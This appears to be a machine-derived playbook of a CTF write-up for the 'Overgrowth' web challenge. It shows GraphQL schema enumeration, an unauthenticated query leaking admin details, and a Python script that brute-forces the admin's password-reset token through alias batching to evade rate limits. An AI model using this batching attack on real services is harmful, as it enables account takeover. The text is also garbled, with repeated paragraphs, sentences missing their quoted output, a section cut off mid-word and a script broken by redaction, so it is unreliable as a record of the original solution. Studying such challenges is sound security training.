# Overgrowth — HI Cyber Con 2026

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1F3584DA0DF78FD8`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Web/Overgrowth/Overgrowth.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Overgrowth/Overgrowth.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

Overgrowth was a gardening supply website powered by a GraphQL API. The challenge hinted that the "head gardener" had access to information unavailable to regular users. Our objective was to obtain the protected flag accessible only to the administrator. The GraphQL endpoint was:

## Concept

The central weakness involved the interaction between GraphQL aliases and password-reset rate limiting. GraphQL permits multiple resolver executions within a single HTTP request. If rate limiting is enforced only at the request boundary, an attacker can multiply the number of sensitive operations performed while consuming comparatively few request allowances. The challenge also demonstrated the risks of exposing administrator account metadata and API keys through unauthenticated GraphQL queries. Appropriate mitigations include limiting GraphQL alias counts and query complexity, enforcing rate limits for each sensitive resolver invocation, using sufficiently unpredictable reset tokens, and re

## Objective

Reproduce the documented solution for Overgrowth — HI Cyber Con 2026 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Challenge Overview
- 2. GraphQL Reconnaissance
- 2. GraphQL Reconnaissance (command 2)
- 3. Information Disclosure

## Tools

python

## Phases

### analysis: 1. Challenge Overview

Overgrowth was a gardening supply website powered by a GraphQL API. The challenge hinted that the "head gardener" had access to information unavailable to regular users. Our objective was to obtain the protected flag accessible only to the administrator. The GraphQL endpoint was:

**Expected:** POST /graphql

### recon: 2. GraphQL Reconnaissance

Visiting /graphql displayed an Ariadne GraphiQL interface. We initially attempted GraphQL introspection using schema, but introspection was disabled. Instead, we used GraphQL validation errors to enumerate available queries, mutations, and object fields. We discovered four queries: And three mutations: These are simplified representations reconstructed from the observed API behavior.

Documented artifact:
type Query {
  products: [Product!]
  user(username: String!): User
  me: User
  flag: String
}

### recon: 2. GraphQL Reconnaissance (command 2)

Visiting /graphql displayed an Ariadne GraphiQL interface. We initially attempted GraphQL introspection using schema, but introspection was disabled. Instead, we used GraphQL validation errors to enumerate available queries, mutations, and object fields. We discovered four queries: And three mutations: These are simplified representations reconstructed from the observed API behavior.

Documented artifact:
type Mutation {
  login(username: String!, password: <REDACTED_SECRET> AuthPayload
  requestPasswordReset(username: String!): Boolean!
  resetPassword(
    username: String!
    token: <REDACTED_SECRET>
    newPassword: String!
  ): Boolean!
}

### analysis: 3. Information Disclosure

The user query was accessible without authentication. We executed: The server responded with: The exposed API key resembled a flag but was intentionally a decoy. We also confirmed that accessing the real flag field without authentication returned: Therefore, we needed to authenticate as the administrator.

Documented artifact:
query {
  user(username: "admin") {
    id
    username
    email
    role
    apiKey
  }
}

**Expected:** returned: Therefore, we needed to authenticate as the administrator.

### analysis: 3. Information Disclosure (command 2)

The user query was accessible without authentication. We executed: The server responded with: The exposed API key resembled a flag but was intentionally a decoy. We also confirmed that accessing the real flag field without authentication returned: Therefore, we needed to authenticate as the administrator.

Documented artifact:
{
  "data": {
    "user": {
      "id": "1",
      "username": "admin",
      "email": "admin@overgrowth.ctf",
      "role": "admin",
      "apiKey": "<REDACTED_FLAG>"
    }
  }
}

**Expected:** returned: Therefore, we needed to authenticate as the administrator.

### analysis: 3. Information Disclosure (command 3)

The user query was accessible without authentication. We executed: The server responded with: The exposed API key resembled a flag but was intentionally a decoy. We also confirmed that accessing the real flag field without authentication returned: Therefore, we needed to authenticate as the administrator.

Documented artifact:
{
  "data": {
    "flag": null
  },
  "errors": [
    {
      "message": "authentication required: log in first"
    }
  ]
}

**Expected:** returned: Therefore, we needed to authenticate as the administrator.

### recon: 4. Discovering Password Reset

Further GraphQL enumeration revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false. This established password recovery as a possible route to administrator access.

Documented artifact:
mutation {
  requestPasswordReset(username: "admin")
}

**Expected:** revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false.

### recon: 4. Discovering Password Reset (command 2)

Further GraphQL enumeration revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false. This established password recovery as a possible route to administrator access.

Documented artifact:
{
  "data": {
    "requestPasswordReset": true
  }
}

**Expected:** revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false.

### recon: 4. Discovering Password Reset (command 3)

Further GraphQL enumeration revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false. This established password recovery as a possible route to administrator access.

Documented artifact:
mutation {
  resetPassword(
    username: "admin"
    token: "1234"
    newPassword: "NewPassword123!"
  )
}

**Expected:** revealed the following mutation: The server returned: We also discovered that password resets could be completed using a token: For an invalid token, the server returned false.

### analysis: 5. Encountering Rate Limiting

While testing recovery-token candidates individually, the application eventually responded with: The server restricted repeated password-reset attempts, preventing straightforward token enumeration through separate HTTP requests. However, GraphQL has a feature called aliases, which allows multiple calls to the same resolver in a single operation. This became the key to the exploit.

**Expected:** HTTP 429
rate limit: too many password reset attempts; slow down

### analysis: 6. GraphQL Alias Batching

Instead of sending separate HTTP requests, we could execute multiple password-reset attempts in one GraphQL mutation. Example: The server evaluated each alias independently and returned a separate result. We verified this behavior with 14 invalid reset-token attempts in a single HTTP request. All aliases executed successfully, each returning false.

Documented artifact:
mutation {
  a: resetPassword(
    username: "admin"
    token: "0000"
    newPassword: "NewPassword123!"
  )

  b: resetPassword(
    username: "admin"
    token: "0001"
    newPassword: "NewPassword123!"
  )

  c: resetPassword(
    username: "admin"
    token: "0002"
    newPassword: "NewPassword123!"
  )
}

**Expected:** returned a separate result.

### exploitation: 8. Automating the Attack

We automated the GraphQL alias technique using Python. The approach was to generate multiple reset-token candidates, build one GraphQL mutation containing many aliases, and inspect the results. A simplified version of the batching logic: We used this technique to test candidate tokens in batches rather than issuing a separate HTTP request for every attempt. A successful reset can be identified by an alias returning true.

```python
import requests

URL = "https://TARGET/graphql"

def check_batch(codes, password):
    fields = []

    for i, code in enumerate(codes):
        fields.append(
            f'''
            c{i}: resetPassword(
                username: "admin"
                token: <REDACTED_SECRET>"
                newPassword: "{password}"
            )
            '''
        )

    query = "mutation {\n" + "\n".join(fields) + "\n}"

    response = requests.post(
        URL,
        json={"query": query},
        timeout=30
    )

    response.raise_for_status()
    return response.json()
```

**Expected:** returning true.

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Web/Overgrowth/Overgrowth.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Overgrowth/Overgrowth.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
